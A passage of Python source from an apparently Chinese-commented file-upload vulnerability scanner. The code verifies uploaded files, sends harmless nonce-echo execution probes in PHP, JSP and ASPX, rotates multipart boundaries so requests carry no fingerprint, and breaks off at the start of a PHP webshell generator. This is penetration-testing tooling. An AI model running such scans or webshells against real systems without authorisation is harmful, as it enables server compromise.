            candidates.append("_htaccess")
        
        def _looks_like_filesystem_path(p: str) -> bool:
            low = (p or "").strip()
            if not low:
                return False
            if low.startswith("\\\\"):
                return True
            if len(low) >= 3 and low[1] == ":" and (low[2] in ("\\", "/")):
                return True
            if low.startswith("/"):
                if any(seg in low for seg in ("/var/", "/usr/", "/etc/", "/home/", "/opt/", "/tmp/")):
                    return True
            return False

        def _candidate_urls_from_leak(leak: str) -> List[str]:
            leak = (leak or "").strip()
            if not leak or _looks_like_filesystem_path(leak):
                return []
            low = leak.lower()
            last = leak.split("?")[0].split("#")[0].rstrip("/")
            last_seg = last.rsplit("/", 1)[-1] if "/" in last else last
            if not ("." in last_seg):
                return []
            matched = False
            for name in candidates:
                n = (name or "").strip().lower()
                if n and (last_seg.lower() == n or n in low):
                    matched = True
                    break
            if not matched and not any(k in low for k in ("/upload", "/uploads", "/files", "/images")):
                return []
            if low.startswith("http://") or low.startswith("https://"):
                return [leak]
            # 在函数内部导入urljoin，避免嵌套函数作用域问题
            from urllib.parse import urljoin as _urljoin
            return [_urljoin(target_url, leak)]

        verification_urls: List[str] = []
        if put_mode:
            # 【M3】PUT 结果优先按其目标路径验证（201/204 后文件在 PUT 路径）
            verification_urls.append(put_url)
            # Location 头 / 207 Multi-Status href 指向真实落点时优先验证
            _put_loc = extract_put_location(
                put_url,
                {k: v for k, v in response.headers.items()},
                response.status_code,
                getattr(response, "content", b"") or b"",
            )
            if _put_loc and _put_loc != put_url:
                if not _put_loc.startswith("http"):
                    from urllib.parse import urljoin as _uj
                    _put_loc = _uj(target_url, _put_loc)
                verification_urls.insert(0, _put_loc)
                result.setdefault('decision_reasons', []).append(
                    f"[M3] PUT 落点 (Location/207 href): {_put_loc}")
        if upload_dir:
            base = upload_dir.rstrip("/")
            for check_filename in candidates:
                if not check_filename:
                    continue
                verification_urls.append(f"{base}/{quote(check_filename, safe='/%._-')}")

        leaked = analysis.get("path_leaked") or ""
        verification_urls.extend(_candidate_urls_from_leak(leaked))

        # 【M7】应用画像验证 URL：verify.url_from=response_field 时按字段取值
        if self._app_profile and str((self._app_profile.verify or {}).get("url_from")) == "response_field":
            _vf = str(self._app_profile.verify.get("field") or "")
            if _vf:
                _prof_url = self._extract_profile_verify_url(response, _vf, target_url)
                if _prof_url:
                    verification_urls.insert(0, _prof_url)
        
        # 【修复】当无路径泄露且未配置upload_dir时，尝试常见上传目录
        if not verification_urls and not leaked:
            from urllib.parse import urljoin, urlparse
            parsed = urlparse(target_url)
            base_url = f"{parsed.scheme}://{parsed.netloc}"
            common_paths = ["/uploads/", "/upload/", "/files/", "/images/", "/assets/"]
            for path in common_paths:
                for check_filename in candidates:
                    if not check_filename:
                        continue
                    verification_urls.append(urljoin(base_url, f"{path}{quote(check_filename, safe='/%._-')}"))

        seen_vu = set()
        
        # 显式响应路径、用户提供目录和通用目录依次加入候选。保留上限，
        # 防止未知目标因重命名候选过多而产生无意义请求。
        max_verify_urls = min(len(verification_urls), 12)
        for idx, u in enumerate(verification_urls):
            if idx >= max_verify_urls:
                break
                
            u = (u or "").strip()
            if not u:
                continue
            if u in seen_vu:
                continue
            if not safe_verification_url(u, target_url):
                if self._on_log_callback:
                    self._on_log_callback(f"[安全] 拒绝跨域或私网验证 URL: {u}")
                continue
            seen_vu.add(u)
            verification_url = u
            attempt = {
                'url': verification_url,
                'status_code': None,
                'content_match': False,
                'marker_match': False,
            }
            try:
                # 添加超时保护，避免验证请求卡住
                check_resp = await asyncio.wait_for(
                    engine.check_file_existence(verification_url),
                    timeout=3.0  # 最多等待3秒
                )
                verification_log = engine.last_traffic_log
                attempt['status_code'] = check_resp.status_code
                if check_resp.status_code != 200:
                    result['verification_attempts'].append(attempt)
                    continue

                content_matches = check_resp.content == content
                marker = b'UploadRanger Security Test File'
                marker_matches = marker in content and marker in check_resp.content
                attempt['content_match'] = bool(content_matches)
                attempt['marker_match'] = bool(marker_matches)
                # 【修复】执行证据链 nonce 化：原先的固定成功标记在全仓库没有
                # 生成端（RCE 判定不可达死代码），针对固定数字串的响应匹配又可
                # 被任何静态原样回显文件的服务器满足（伪证据）。
                # 改为：本轮唯一 nonce 被回显，且响应字节与原文件不一致——
                # 静态回显无法同时满足"回显 nonce"与"响应 ≠ 原文件"，二者同时
                # 成立才认定脚本实际执行。nonce 为空时不参与判定（避免前缀
                # "UploadRanger_" 误命中无害内容自身的说明文字）。
                nonce_marker = f"UploadRanger_{self._scan_nonce}".encode() if getattr(self, '_scan_nonce', '') else b""
                nonce_matches = bool(nonce_marker) and nonce_marker in content and nonce_marker in check_resp.content
                attempt['nonce_match'] = bool(nonce_matches)
                # 【二轮加固】执行判定追加"语言标签已消费"条件：探针真实执行时
                # 解释器会吞掉 <?php / <% 标签，而任何静态/包装回显（文本预览页、
                # 错误页内嵌文件内容）都会保留标签。回显 nonce 且标签仍原样存在
                # → 只是内容被转述，不是执行。
                _probe_tag = b""
                _ptype = str(payload.get('type', ''))
                if 'php' in _ptype:
                    _probe_tag = b"<?php"
                elif _ptype.startswith(('exec_probe_jsp', 'exec_probe_aspx')) or 'jsp' in _ptype or 'aspx' in _ptype:
                    _probe_tag = b"<%"
                _tag_absent = (not _probe_tag) or (_probe_tag not in check_resp.content)
                if nonce_marker and nonce_marker in check_resp.content and check_resp.content != content and _tag_absent:
                    verified_execution = True
                    result['verified_execution'] = True
                # 仅 HTTP 200 不足以证明是本轮上传：共享目录中的 stale 文件也可能返回 200。
                # 安全模式要求内容指纹一致；执行模式可由实际执行证据建立关联。
                # 文本型安全测试文件可能被服务端包装；稳定标记可补充字节级
                # 比对。图片转码等不可逆处理仍维持待验证，避免 200 误报。
                verified_upload = bool(content_matches or marker_matches or nonce_matches or verified_execution)
                if verified_upload:
                    result['verified_upload'] = True
                    result['path_leaked'] = result.get('path_leaked') or verification_url
                    result['verification_url'] = verification_url
                    if verification_log is not None:
                        verification_log.parent_log_id = result['log_id']
                        verification_log.is_verification = True
                        verification_log.is_success = True
                        result['verification_log_id'] = verification_log.id
                        if self._traffic_update_cb:
                            self._traffic_update_cb(verification_log.id, True)
                    result['verification'] = {
                        'verified': True,
                        'status': 'success',
                        'content_match': bool(content_matches),
                        'marker_match': bool(marker_matches),
                        'execution_confirmed': bool(verified_execution),
                    }

                    result['verification_attempts'].append(attempt)
                    break
                result['verification_attempts'].append(attempt)
            except Exception as exc:
                attempt['error'] = str(exc)
                result['verification_attempts'].append(attempt)
                continue
        
        # 【修复】验证优先，但无法验证时保留高置信度分析结果
        if verified_upload:
            result['is_success'] = True
            result['success_probability'] = 100
            result['confidence_level'] = 'high'
        else:
            # 未通过实际访问验证时只能保留 PENDING，不创建高危漏洞。
            result['is_success'] = False
            result['verification_tier'] = 'PENDING'
            result['success_probability'] = analysis['success_probability']
            result.setdefault('decision_reasons', []).append('响应疑似成功，但文件访问验证未通过')
            # 【M7】画像豁免信号：MIME/魔数校验拒绝属预期安全设计，附加说明
            # 帮助人工降噪（只补充理由，不改变 PENDING 语义与证据链）。
            _sig = self._profile_exempt_signal(response)
            if _sig:
                _rule = evaluate_exempt(self._app_profile, _sig)
                if _rule:
                    result['verification_tier'] = 'PENDING_EXEMPT'
                    result.setdefault('decision_reasons', []).append(
                        f"[画像豁免:{self._app_profile.id}] {_rule['reason']}")
        
        # 构造发现结果
        if verified_execution:
            result['is_vulnerability'] = True
            result['finding'] = self.analyzer.create_finding(
                name=f"远程代码执行 ({payload.get('type', 'unknown')})",
                description=f"成功上传并执行 {payload.get('type', 'unknown')} 文件",
                risk_level=RISK_CRITICAL,
                confidence=CONFIDENCE_CERTAIN,
                url=target_url,
                payload=actual_filename,
                proof=f"文件可在 {verification_url} 访问并执行代码",
                remediation="验证文件扩展名白名单，禁用上传目录的执行权限",
                request_data=request_evidence or f"{req_headers}\r\n\r\n{req_body}",
                response_data=f"HTTP/1.1 {response.status_code}\r\n{res_headers}\r\n\r\n{response.text}"
            )
        elif verified_upload:
            # 文件能被访问并不等于任意文件上传漏洞：正常图片、文档或
            # 以安全扩展名结尾的双扩展名都可能是预期业务。只有服务端
            # 实际保留危险最终扩展名时才可确认高危；其他情况保留上传
            # 证据供人工结合执行链、SVG 渲染或服务器解析规则继续验证。
            from config import SCAN_CONFIG
            final_ext = actual_filename.rsplit('.', 1)[-1].lower() if '.' in actual_filename else ''
            dangerous_exts = {str(ext).lower().lstrip('.') for ext in SCAN_CONFIG['dangerous_extensions']}
            if final_ext in dangerous_exts:
                result['is_vulnerability'] = True
                result['finding'] = self.analyzer.create_finding(
                    name=f"任意文件上传 ({payload.get('type', 'unknown')})",
                    description=f"成功上传并可访问危险扩展名 .{final_ext} 文件",
                    risk_level=RISK_HIGH,
                    confidence=CONFIDENCE_CERTAIN,
                    url=target_url,
                    payload=actual_filename,
                    proof=f"危险扩展名文件可在 {verification_url} 访问",
                    remediation="使用服务端白名单校验文件类型，并禁止上传目录执行脚本",
                    request_data=request_evidence or f"{req_headers}\r\n\r\n{req_body}",
                    response_data=f"HTTP/1.1 {response.status_code}\r\n{res_headers}\r\n\r\n{response.text}"
                )
            else:
                result['verification_tier'] = 'PENDING'
                result.setdefault('decision_reasons', []).append(
                    f"已验证上传 .{final_ext or '无扩展名'} 文件，但缺少可执行最终扩展名或执行证据"
                )
        
        # 【新增】更新 TrafficLog 的 is_success 状态（用于 TrafficViewer 颜色渲染）
        if _current_log is not None:
            is_success = result.get('is_success', False)
            _current_log.is_success = is_success
            # 发送更新信号，让 TrafficViewer 刷新颜色
            if self._traffic_update_cb:
                self._traffic_update_cb(_current_log.id, is_success)
        
        # 发送结果到回调（用于实时显示）
        # 【修复 P1-3】熔断（self._aborted）后同批在飞任务的完成结果不再回调——
        # 否则并发窗口内的在飞 405 会继续产生结果行（实测 9 个 > 阈值 5）。
        callback = self._on_result_callback
        if result and callback and not getattr(self, "_aborted", False):
            try:
                callback(result)
            except Exception:
                pass
        
        return result

    # ------------------------------------------------------------------
    # v1.4.0 (M6/M7) 辅助方法
    # ------------------------------------------------------------------

    async def _upload_with_fallback(self, engine: AsyncHTTPClient, target_url: str,
                                    file_param: str, filename: str, content: bytes,
                                    content_type: str):
        """【修复 P1】上传统一入口：模板模式走模板发送（保持用户请求形态），
        否则 httpx multipart。M6 渲染探针经由此入口，模板模式下不再绕过
        模板直发 multipart（形态错位导致探针打到错误端点）。"""
        if self._request_template is not None and self._request_template.file_parts:
            return await self._send_template_payload(engine, filename, content, content_type)
        return await engine.upload_file(
            url=target_url, file_field_name=file_param, filename=filename,
            file_content=content, content_type=content_type)

    def _fill_evidence_from_log(self, result: dict, log: Optional[TrafficLog]) -> dict:
        """【修复 P2】把本轮 TrafficLog 的请求/响应证据回填进结果行。

        M6 渲染探针此前所有 return 路径的 request_headers/request_body/
        response_headers/response_body 均为空串，GUI 结果表选中探针行后
        请求/响应详情面板空白。TrafficLog 本身记录了完整内容（由
        engine._log_traffic/_log_raw_traffic 生成），直接回填即可。
        """
        if log is None:
            return result
        if not result.get("log_id"):
            result["log_id"] = log.id
        if not result.get("request_headers"):
            result["request_headers"] = log.request_headers
            result["request_body"] = log.request_body
        if not result.get("response_headers"):
            result["response_headers"] = log.response_headers
            result["response_body"] = log.response_body
        return result

    async def _run_render_probe(self, engine: AsyncHTTPClient, target_url: str,
                                file_param: str, payload: dict,
                                upload_dir: Optional[str]) -> dict:
        """【M6】二次渲染探针：干净图上传 → 同源回读 → 字节对比 → 稳定区变体。

        基于 GD 实验结论（全量重编码、无元数据存活）的诚实实现：
        - 回读字节 == 原图 → 目标未二次渲染，注入内容可持久化（可信证据）
        - 回读不同且 marker 未存活 → 判定二次渲染；PNG 画像可尝试向渲染产物
          插入 tEXt（适用于 PIL/ImageMagick 类保留元数据的管线），失败则显式
          记录"自检失败"，不虚报成功。
        """
        from payloads.polyglot_builder import PolyglotBuilder
        on_log = self._on_log_callback
        fmt = str(payload.get("render_fmt") or "png")
        original = payload["content"]
        probe_name = payload.get("filename") or f"renderprobe_{self._scan_nonce}.{fmt}"
        nonce_marker = f"UploadRanger_{self._scan_nonce}".encode()
        _log_a = None

        async def _fetch_first(candidates):
            for name in candidates[:3]:
                if not name:
                    continue
                if str(name).startswith("http"):
                    # 【实测修复】分析器已给出绝对 URL（如 WP source_url /
                    # /wp-content/uploads/... 路径）时直接使用
                    url = str(name)
                else:
                    base = (upload_dir or urljoin(target_url, "/uploads/")).rstrip("/")
                    url = f"{base}/{quote(name, safe='/%._-')}"
                if not safe_verification_url(url, target_url):
                    continue
                try:
                    resp = await asyncio.wait_for(engine.check_file_existence(url), timeout=5)
                    if resp.status_code == 200:
                        return url, resp.content
                except Exception:
                    continue
            return None, None

        # 阶段 A：上传干净图并回读
        try:
            resp_a = await self._upload_with_fallback(
                engine, target_url, file_param, probe_name,
                original, self._mime_for_ext(fmt))
            _log_a = engine.last_traffic_log
        except Exception as exc:
            self._consecutive_net_errors = getattr(self, "_consecutive_net_errors", 0) + 1
            self._last_net_error = f"{type(exc).__name__}: {exc}"
            return self._fill_evidence_from_log({"filename": probe_name, "payload_type": payload.get("type"),
                    "status_code": 0, "is_success": False, "success_probability": 0,
                    "path_leaked": "", "response_length": 0, "confidence_level": "low",
                    "decision_reasons": [f"[M6] 阶段A上传失败: {exc}"],
                    "log_id": None, "verification_attempts": [],
                    "is_vulnerability": False, "finding": None,
                    "request_headers": "", "request_body": "",
                    "response_headers": "", "response_body": "",
                    "response_body_bytes": b""}, None)
        self._consecutive_net_errors = 0
        _hints_a = getattr(self._app_profile, "success_fields", None) if self._app_profile else None
        analysis_a = self.analyzer.analyze_upload_response(resp_a, probe_name, json_success_hints=_hints_a)
        # 候选回读 URL：响应泄露路径优先（path_leaked / 画像字段），再退回文件名猜测
        cands = list(analysis_a.get("verify_filenames") or [probe_name])
        _leaked_a = analysis_a.get("path_leaked") or ""
        if _leaked_a:
            _leaked_url = _leaked_a if _leaked_a.startswith("http") else urljoin(target_url, _leaked_a)
            if _leaked_url not in cands:
                cands.insert(0, _leaked_url)

        def _json_url_candidates(resp) -> list:
            """JSON 响应常见 URL 字段兜底（WP source_url/link/guid、Strapi url 等）。
            REST JSON 中 URL 常为 `\\/` 转义形态，正则抽取不可靠，直接走结构化解析。"""
            out = []
            try:
                _j = json.loads(resp.text)
            except Exception:
                return out
            if not isinstance(_j, dict):
                if isinstance(_j, list) and _j and isinstance(_j[0], dict):
                    _j = _j[0]
                else:
                    return out
            # C-3：仅保留文件直链字段；link/guid 指向 HTML 附件页，回读会错位
            for _fld in ("source_url", "url"):
                _v = _j.get(_fld)
                if isinstance(_v, dict):
                    _v = _v.get("rendered")
                if isinstance(_v, str) and _v.strip():
                    _u = _v.strip() if _v.strip().startswith("http") else urljoin(target_url, _v.strip())
                    if _u not in out:
                        out.append(_u)
            return out

        cands.extend(_json_url_candidates(resp_a))
        fetch_url, fetched = await _fetch_first(cands)
        if not fetched:
            return self._fill_evidence_from_log({"filename": probe_name, "payload_type": payload.get("type"),
                    "status_code": resp_a.status_code, "is_success": False,
                    "success_probability": analysis_a.get("success_probability", 0),
                    "path_leaked": analysis_a.get("path_leaked") or "",
                    "response_length": len(resp_a.content or b""),
                    "confidence_level": "low",
                    "decision_reasons": ["[M6] 无法回读上传文件（无上传目录/路径泄露），跳过对比"],
                    "log_id": _log_a.id if _log_a else None,
                    "verification_attempts": [], "is_vulnerability": False,
                    "finding": None, "request_headers": "", "request_body": "",
                    "response_headers": "", "response_body": "",
                    "response_body_bytes": b""}, _log_a)
        report = PolyglotBuilder.diff_render_report(original, fetched, nonce_marker)
        variant, note = PolyglotBuilder.build_stable_region_variant(
            original, fetched, f"UploadRanger_{self._scan_nonce}".encode("utf-8"), fmt)
        reasons = [
            f"[M6] 回读对比: byte_equal={report['byte_equal']} "
            f"marker_survived={report['marker_survived']} "
            f"re_rendered={report['re_rendered']} "
            f"稳定区={report['stable_region_count']}处/最大{report['largest_stable']}B",
            f"[M6] 变体构造: {note}",
        ]
        if variant is None:
            # 自检失败要可见：二次渲染 + 稳定区构造不可行的显式日志
            if on_log:
                on_log(f"[M6自检] {fmt.upper()} 目标已二次渲染且稳定区构造不可行"
                       f"（GD/管线重编码，注入内容不存活）——如实记录，不虚报成功")
            return self._fill_evidence_from_log({"filename": probe_name, "payload_type": payload.get("type"),
                    "status_code": resp_a.status_code, "is_success": False,
                    "success_probability": 0,
                    "path_leaked": fetch_url,
                    "response_length": len(fetched), "confidence_level": "low",
                    "decision_reasons": reasons + ["[M6] 二次渲染确认：无稳定区可用变体"],
                    "log_id": _log_a.id if _log_a else None,
                    "verification_url": fetch_url,
                    "verification_attempts": [{"url": fetch_url, "status_code": 200,
                                               "content_match": False, "marker_match": False}],
                    "is_vulnerability": False, "finding": None,
                    "request_headers": "", "request_body": "",
                    "response_headers": "", "response_body": "",
                    "response_body_bytes": fetched[:65536],
                    "re_rendered": True}, _log_a)
        # 阶段 B/C：上传稳定区变体并复验 nonce
        # 【修复 P2-8】变体文件名后缀跟随探针当前 ext（探针 ext 已随所选后缀
        # 归一）；render_fmt 保留原始格式（PIL 对比逻辑不变）。
        variant_name = f"rendervar_{self._scan_nonce}.{str(payload.get('ext', fmt)).lstrip('.')}"
        try:
            resp_b = await self._upload_with_fallback(
                engine, target_url, file_param, variant_name,
                variant, self._mime_for_ext(fmt))
            _log_b = engine.last_traffic_log
        except Exception as exc:
            return self._fill_evidence_from_log({"filename": variant_name, "payload_type": payload.get("type"),
                    "status_code": 0, "is_success": False, "success_probability": 0,
                    "path_leaked": "", "response_length": 0, "confidence_level": "low",
                    "decision_reasons": reasons + [f"[M6] 变体上传失败: {exc}"],
                    "log_id": _log_a.id if _log_a else None,
                    "verification_attempts": [], "is_vulnerability": False,
                    "finding": None, "request_headers": "", "request_body": "",
                    "response_headers": "", "response_body": "",
                    "response_body_bytes": b""}, _log_a)
        analysis_b = self.analyzer.analyze_upload_response(
            resp_b, variant_name,
            json_success_hints=getattr(self._app_profile, "success_fields", None) if self._app_profile else None)
        cands_b = list(analysis_b.get("verify_filenames") or [variant_name])
        _leaked_b = analysis_b.get("path_leaked") or ""
        if _leaked_b:
            _leaked_url_b = _leaked_b if _leaked_b.startswith("http") else urljoin(target_url, _leaked_b)
            if _leaked_url_b not in cands_b:
                cands_b.insert(0, _leaked_url_b)
        cands_b.extend(_json_url_candidates(resp_b))
        verify_url2, fetched2 = await _fetch_first(cands_b)
        verified = bool(fetched2 and nonce_marker in fetched2)
        reasons.append(f"[M6] 变体复验: nonce 回读={'命中' if verified else '未命中'}")
        if verified and on_log:
            on_log(f"[M6] {fmt.upper()} 稳定区变体在目标侧存活（未二次渲染或管线保留元数据），"
                   f"验证 URL: {verify_url2}")
        result = {
            "filename": variant_name, "payload_type": payload.get("type"),
            "payload_source": "builtin", "strategy": "render_probe",
            "description": payload.get("desc", ""),
            "status_code": resp_b.status_code,
            "is_success": verified,
            "is_redirect": False,
            "success_probability": 100 if verified else analysis_b.get("success_probability", 0),
            "path_leaked": verify_url2 or analysis_b.get("path_leaked") or "",
            "response_length": len(fetched2 or b""),
            "confidence_level": "high" if verified else "low",
            "decision_reasons": reasons,
            "server_filename": analysis_b.get("server_filename"),
            "log_id": _log_b.id if _log_b else (_log_a.id if _log_a else None),
            "verification_url": verify_url2,
            "verification_attempts": [{"url": verify_url2, "status_code": 200,
                                       "content_match": bool(fetched2 == variant),
                                       "marker_match": False,
                                       "nonce_match": verified}] if verify_url2 else [],
            "is_vulnerability": False,
            "finding": None,
            "request_headers": "", "request_body": "",
            "response_headers": "", "response_body": "",
            "response_body_bytes": (fetched2 or b"")[:65536],
        }
        if verified:
            result["verified_upload"] = True
            result["verification_tier"] = "PENDING"
            result["render_stable_confirmed"] = True
            result.setdefault("decision_reasons", []).append(
                "已验证注入内容持久化（最终扩展名为图片，按既有规则保留 PENDING 证据不升级高危）")
        return self._fill_evidence_from_log(
            self._fill_evidence_from_log(result, _log_b), _log_a)

    def _extract_profile_verify_url(self, response: Any, field: str, base_url: str) -> Optional[str]:
        """【M7】从响应 JSON 提取画像验证字段（支持顶层/ data 包装/数组首元素）。"""
        try:
            data = json.loads(response.text)
        except Exception:
            return None
        value = None
        if isinstance(data, dict):
            value = data.get(field)
            if not value and isinstance(data.get("data"), dict):
                value = data["data"].get(field)
            if not value and isinstance(data.get("data"), list) and data["data"]:
                value = data["data"][0].get(field) if isinstance(data["data"][0], dict) else None
        elif isinstance(data, list) and data and isinstance(data[0], dict):
            value = data[0].get(field)
        if isinstance(value, str) and value.strip():
            from urllib.parse import urljoin as _uj
            return _uj(base_url, value.strip())
        return None

    def _profile_exempt_signal(self, response: Any) -> Optional[str]:
        """【M7】检测响应中的画像豁免信号（mime_rejected / image_reencoded）。"""
        if not self._app_profile:
            return None
        try:
            text = (response.text or "")
        except Exception:
            text = ""
        status = getattr(response, "status_code", 0)
        low = text.lower()
        if status in (400, 415, 422, 403) and any(
                k in low for k in ("failed upload verification", "file type not allowed",
                                   "unsupported", "validationerror", "mimetype",
                                   "不允许", "类型不允许")):
            return "mime_rejected"
        return None

    @staticmethod
    def _payload_key(payload: dict) -> tuple:
        """Use upload-relevant fields for deterministic de-duplication."""
        content = payload.get("content", b"")
        if isinstance(content, str):
            content = content.encode("utf-8")
        return (
            str(payload.get("filename") or ""),
            str(payload.get("ext") or "").lower().lstrip("."),
            str(payload.get("fake_content_type") or "application/octet-stream").lower(),
            bytes(content),
        )

    def _normalize_custom_payloads(
        self, custom_payloads: Optional[List[dict]], selected_extensions: Optional[List[str]]
    ) -> List[dict]:
        """Validate GUI/API custom payloads before they enter multipart construction."""
        allowed = None
        if selected_extensions:
            allowed = {str(ext).lower().lstrip(".") for ext in selected_extensions}
        normalized: List[dict] = []
        for index, item in enumerate(custom_payloads or []):
            if not isinstance(item, dict) or item.get("enabled", True) is False:
                continue
            filename = str(item.get("filename") or "custom.bin").replace("/", "_").replace("\\", "_").strip()
            filename = filename.lstrip(".") or "custom.bin"
            ext = str(item.get("ext") or filename.rsplit(".", 1)[-1] if "." in filename else "bin").lower().lstrip(".")
            if allowed is not None and ext not in allowed:
                continue
            content = item.get("content", b"")
            if isinstance(content, str):
                content = content.encode("utf-8")
            elif not isinstance(content, bytes):
                content = bytes(content)
            normalized.append({
                "type": str(item.get("type") or "custom_payload"),
                "ext": ext,
                "filename": filename,
                "content": content,
                "fake_content_type": str(item.get("content_type") or item.get("fake_content_type") or "application/octet-stream"),
                "desc": str(item.get("description") or item.get("name") or f"Custom payload {index + 1}"),
                "source": "custom",
                "strategy": "custom",
                "priority": int(item.get("priority", 100)),
            })
        normalized.sort(key=lambda payload: payload.get("priority", 100), reverse=True)
        return self._merge_payloads(normalized)

    def _merge_payloads(self, *groups: List[dict]) -> List[dict]:
        """Keep custom entries first and preserve every distinct upload request."""
        merged: List[dict] = []
        seen = set()
        for group in groups:
            for raw in group or []:
                payload = dict(raw)
                payload.setdefault("source", "builtin")
                key = self._payload_key(payload)
                if key not in seen:
                    seen.add(key)
                    merged.append(payload)
        return merged

    def _unique_scan_filename(self, filename: str) -> str:
        name = str(filename or "upload.bin").replace("\\", "_").replace("/", "_")
        # 隐藏配置文件通常要求精确文件名（例如 .htaccess），不能加前缀。
        # 其验证仍依赖响应/内容证据，避免把普通文件的唯一命名策略带入此类规则。
        if name.startswith("."):
            return name
        prefix = f"ur_{self._scan_nonce}_"
        return name if name.startswith(prefix) else prefix + name
    
    def _mime_for_ext(self, ext: str) -> str:
        """按扩展名返回常规 MIME 类型（未识别时回退 application/octet-stream）。

        请求按类型自动变化：除 mime_fake 系（仍用伪造值）外，文件 part 的
        Content-Type 不再一律 application/octet-stream。
        """
        mime_map = {
            "jpg": "image/jpeg",
            "jpeg": "image/jpeg",
            "png": "image/png",
            "gif": "image/gif",
            "bmp": "image/bmp",
            "webp": "image/webp",
            "svg": "image/svg+xml",
            "html": "text/html",
            "htm": "text/html",
            "pdf": "application/pdf",
            "doc": "application/msword",
            "docx": "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
            "xls": "application/vnd.ms-excel",
            "xlsx": "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
            "ppt": "application/vnd.ms-powerpoint",
            "pptx": "application/vnd.openxmlformats-officedocument.presentationml.presentation",
            "txt": "text/plain",
            "xml": "application/xml",
            "json": "application/json",
        }
        return mime_map.get(str(ext or "").lower().lstrip("."), "application/octet-stream")

    def _next_boundary(self) -> str:
        """生成 multipart boundary：在三种风格间轮换并附加随机后缀。

        避免整个扫描过程使用单一 boundary 形成指纹特征（原 RawHTTPClient
        固定 ----WebKitFormBoundaryUploadRanger 前缀）。
        """
        if not hasattr(self, '_boundary_style'):
            self._boundary_style = 0
        style = self._boundary_style % 3
        self._boundary_style += 1
        if style == 0:
            # WebKit 风格：----WebKitFormBoundary + 16 位随机
            rand16 = ''.join(random.choice(
                'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
            ) for _ in range(16))
            return f"----WebKitFormBoundary{rand16}"
        if style == 1:
            # UploadRanger 风格：带本轮扫描 nonce + 8 位随机
            return f"----UploadRangerBoundary{getattr(self, '_scan_nonce', '')}{random.randint(10**7, 10**8 - 1)}"
        # 浏览器原生风格：--------------------------- + 19 位随机
        return f"---------------------------{random.randint(10**18, 10**19 - 1)}"

    async def _send_template_payload(self, engine, filename: str, content: bytes, content_type: str):
        if not self._request_template or not self._request_template.file_parts:
            raise ValueError("RequestTemplate 未包含文件字段")
        field = self._request_template.file_parts[0].field
        mutated = mutate_file(self._request_template, field, filename, content, content_type)
        # 【新增】multipart 边界按请求轮换：用户导入的模板通常携带固定 boundary，
        # 这里重写为每请求随机值，避免单一 boundary 指纹（原始模板保持不变）。
        ct_key = next((k for k in mutated.headers if str(k).lower() == "content-type"), None)
        if ct_key and "multipart/form-data" in str(mutated.headers[ct_key]).lower():
            ctype_head = str(mutated.headers[ct_key]).split("boundary=", 1)[0].rstrip("; ").strip()
            if not ctype_head:
                ctype_head = "multipart/form-data"
            mutated.headers[ct_key] = f"{ctype_head}; boundary={self._next_boundary()}"
        raw = build_raw_request(mutated)
        head, _, body = raw.partition(b"\r\n\r\n")
        headers = {}
        for line in head.split(b"\r\n")[1:]:
            if b":" in line:
                key, value = line.split(b":", 1)
                headers[key.decode("latin-1")] = value.decode("latin-1").strip()
        return await engine.request(mutated.method, mutated.url, headers=headers, content=body)

    def _log_raw_traffic(
        self,
        engine: AsyncHTTPClient,
        method: str,
        url: str,
        req_note: str,
        raw_resp,
    ) -> Optional[TrafficLog]:
        """记录流量日志，返回创建的 TrafficLog 对象"""
        if not self._traffic_cb:
            return None
        engine.request_counter += 1
        req_headers_text = ""
        req_body_text = req_note or ""
        raw_req = getattr(raw_resp, "raw_request", b"") or b""
        if raw_req:
            try:
                hdr_end = raw_req.find(b"\r\n\r\n")
                if hdr_end != -1:
                    req_headers_text = raw_req[:hdr_end].decode("latin-1", errors="replace")
                    body_bytes = raw_req[hdr_end + 4 :]
                    req_body_text = engine._format_request_body(body_bytes)
                else:
                    req_headers_text = raw_req.decode("latin-1", errors="replace")
            except Exception:
                req_headers_text = ""
        res_headers = "\n".join(f"{k}: {v}" for k, v in raw_resp.headers.items())
        res_body = engine._format_response_body(raw_resp.text, raw_resp.content)
        log = TrafficLog(
            id=engine.request_counter,
            timestamp=datetime.now().strftime("%H:%M:%S"),
            method=method,
            url=url,
            status_code=raw_resp.status_code,
            request_headers=req_headers_text,
            request_body=req_body_text,
            response_headers=res_headers,
            response_body=res_body,
            response_body_bytes=getattr(raw_resp, "content", b"") or b"",
            request_raw=raw_req,
        )
        self._traffic_cb(log)
        return log  # 【新增】返回 log 对象以便后续更新 is_success
    
    def _generate_harmless_content(self, lang: str, marker: str = "Test") -> bytes:
        """生成安全模式下的纯文本内容（不含任何可执行代码）

        内容内嵌每轮扫描唯一的 nonce 标记（UploadRanger_{scan_nonce}），
        供验证段建立"确属本轮上传"的证据链（内容指纹/标记/执行 nonce）。
        """
        from config import VERSION
        # getattr 防御：单测等场景可能未经过 scan() 初始化 _scan_nonce
        nonce = getattr(self, '_scan_nonce', '')
        content = f"""<!--
    ================================================
    UploadRanger Security Test File
    ================================================
    This file is generated by UploadRanger v{VERSION}
    Only for security testing purposes
    
    Warning:
    - This is a harmless content file
    - No executable code is included
    - For authorized security testing only
    
    Language: {lang}
    Marker: {marker}
    ================================================
-->
<!DOCTYPE html>
<html>
<head>
    <title>UploadRanger Security Test - {lang}</title>
    <meta charset="utf-8">
</head>
<body>
    <h1>UploadRanger Security Test File</h1>
    <p>This file is generated by UploadRanger for security testing</p>
    <p>Extension: {lang}</p>
    <p>Marker: {marker}</p>
    <p>Nonce: UploadRanger_{nonce}</p>
    <hr>
    <p><small>Generated by UploadRanger v{VERSION}</small></p>
</body>
</html>"""
        return content.encode('utf-8')

    def _generate_exec_probe(self, lang: str, nonce: str) -> bytes:
        """生成无害执行探针：仅回显随机标识，不含任何危险操作。

        安全模式下用于验证上传目录是否真的解析脚本：服务器执行该文件时
        会原样输出 UploadRanger_{nonce}，验证段据此建立执行证据
        （回显 nonce 且响应字节 != 原文件才算执行）。
        """
        if lang == "PHP":
            return f"<?php echo 'UploadRanger_{nonce}'; ?>".encode("utf-8")
        if lang == "JSP":
            return f"<% out.println(\"UploadRanger_{nonce}\"); %>".encode("utf-8")
        if lang == "ASP.NET":
            return f"<%= \"UploadRanger_{nonce}\" %>".encode("utf-8")
        # 未知语言退化为纯文本标记（不产生执行语义）
        return f"UploadRanger_{nonce}".encode("utf-8")
    
    def _generate_php_webshell(self, password: str, shell_type: str = "基础eval") -> bytes:
        """根据类型生成PHP WebShell"""
        if shell_type == "基础eval":
